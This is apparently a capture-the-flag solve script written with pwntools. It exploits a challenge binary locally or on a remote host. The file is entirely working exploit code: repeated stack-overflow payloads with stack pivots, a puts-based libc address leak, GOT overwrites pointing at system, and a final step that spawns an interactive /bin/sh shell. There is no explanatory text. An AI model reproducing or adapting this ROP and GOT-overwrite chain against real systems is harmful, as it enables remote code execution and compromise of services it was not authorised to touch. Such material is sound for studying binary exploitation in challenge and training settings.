from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    return p64(_data, endian)
chall = conn()

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    _sendline(b'Multiplayer', b'1')
    _main = 0x4011bc
    payload = b'a' * 0x40 + p(0x404a00) + p(_main + 8) + b'\n'
    _send(b'Enter world name:', payload)
    _sendline(b'2. Creative', b'1')
    _sendline(b'2. Exit', b'2')

    _sendline(b'Multiplayer', b'1')
    _puts_got = 0x404000
    _pop_rbp = 0x40115d
    _mov_eax_rbp = 0x4011B7
    _puts = 0x401367
    payload = b'a' * 4 + p(_puts_got) + b'a' * 4 + p(_pop_rbp) + p(0x404a00) + p(_pop_rbp + 1) + p(_puts) + p(_puts_got) * 2 + p(0x404a00) + p(_pop_rbp) + p(0x404a00 - 0x38) + p(_mov_eax_rbp) + b'\n'
    _send(b'Enter world name:', payload)
    _sendline(b'2. Creative', b'1')
    _sendline(b'2. Exit\n', b'2')
    libc.address = int.from_bytes(chall.recvline()[:-1], 'little') - 0x77980
    log.info(f"Libc: {hex(libc.address)}")
    chall.sendline(b'1')

    _sendline(b'Multiplayer', b'1')
    payload = b'a' * 0x28 + p(_pop_rbp) + p(0x404b00) + p(_main + 8) + p(0x404b00) + p(_main + 8) + b'\n'
    _send(b'Enter world name:', payload)

    _sendline(b'Multiplayer', b'1')
    _gets = 0x40125F
    payload = b'\x00' * 0x40 + p(_puts_got + 0x40 + 8) + p(_gets) + b'\n'
    _send(b'Enter world name:', payload)
    _sendline(b'2. Creative', b'1')
    _sendline(b'2. Exit\n', b'2')
    _sendline(b'2. Creative', b'1')
    _sendline(b'2. Exit\n', b'1')

    _sendline(b'Multiplayer', b'1')
    payload = b'/bin/sh\x00' + p(libc.sym['system']) + p(libc.address + 0x52150) + p(libc.sym['exit']) + p(libc.sym['sleep']) + b'\n'
    _send(b'Enter world name:', payload)
    _sendline(b'2. Creative', b'1')
    _sendline(b'2. Exit\n', b'1')
    _sendline(b'Multiplayer', b'1')
    chall.sendline(b'/bin/sh\x00')
    check()

if __name__ == "__main__":
    main()
